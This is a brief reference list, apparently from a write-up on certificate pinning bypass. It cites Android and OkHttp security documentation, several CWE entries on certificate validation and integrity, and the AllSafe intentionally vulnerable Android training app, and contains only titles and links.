- Android Developers — Network security configuration: <https://developer.android.com/privacy-and-security/security-config>
- OkHttp — HTTPS / CertificatePinner documentation: <https://square.github.io/okhttp/features/https/>
- CWE-295 — Improper Certificate Validation: <https://cwe.mitre.org/data/definitions/295.html>
- CWE-693 — Protection Mechanism Failure: <https://cwe.mitre.org/data/definitions/693.html>
- CWE-471 — Modification of Assumed-Immutable Data (MAID) (repackaging/integrity context): <https://cwe.mitre.org/data/definitions/471.html>
- AllSafe training application — intentionally vulnerable Android security lab (Google Play/opensource training app; challenge 10: Certificate Pinning Bypass).
